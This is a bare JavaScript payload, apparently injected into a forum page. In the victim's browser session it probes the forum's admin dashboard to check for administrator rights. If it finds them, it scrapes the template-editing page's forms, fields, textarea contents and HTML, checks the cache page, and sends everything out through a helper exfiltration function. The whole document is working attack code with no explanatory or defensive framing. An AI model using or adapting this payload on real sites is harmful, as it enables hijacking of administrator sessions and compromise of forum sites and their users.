(async () => {
  const X = window.__X, out = { at: location.href, admin: false };
  try {
    const d = await X.g('/forums/admin/dashboard.php');
    out.dash = { s: d.s, deny: /proper permission/.test(d.t) };
    out.admin = d.s === 200 && !out.dash.deny;
    if (out.admin) {
      const e = await X.g('/forums/admin/edittemplate.php');
      out.et = { s: e.s, len: e.t.length };
      const doc = new DOMParser().parseFromString(e.t, 'text/html');
      out.forms = [...doc.forms].map(f => ({ a: f.getAttribute('action'), m: (f.getAttribute('method') || '').toUpperCase(), els: [...f.elements].map(x => x.tagName + ':' + x.name + '[' + (x.type || '') + ']=' + (x.type === 'submit' || x.tagName === 'BUTTON' ? x.value : '') + (x.tagName === 'SELECT' ? '{' + [...x.options].map(o => o.value).join('|') + '}' : '') + '#len' + (x.value || '').length) }));
      out.textareas = [...doc.querySelectorAll('textarea')].map(t => ({ n: t.name, i: t.id, len: (t.value || '').length, head: (t.value || '').slice(0, 200) }));
      out.inputs = [...doc.querySelectorAll('input,select')].slice(0, 60).map(t => t.tagName + ':' + t.name + '=' + (t.value || ''));
      out.head = e.t.slice(0, 3000);
      const s = await X.g('/forums/admin/cache.php'); out.cache = { s: s.s, deny: /proper permission/.test(s.t) };
    }
  } catch (x) { out.err = String(x); }
  X.ex(out);
})();
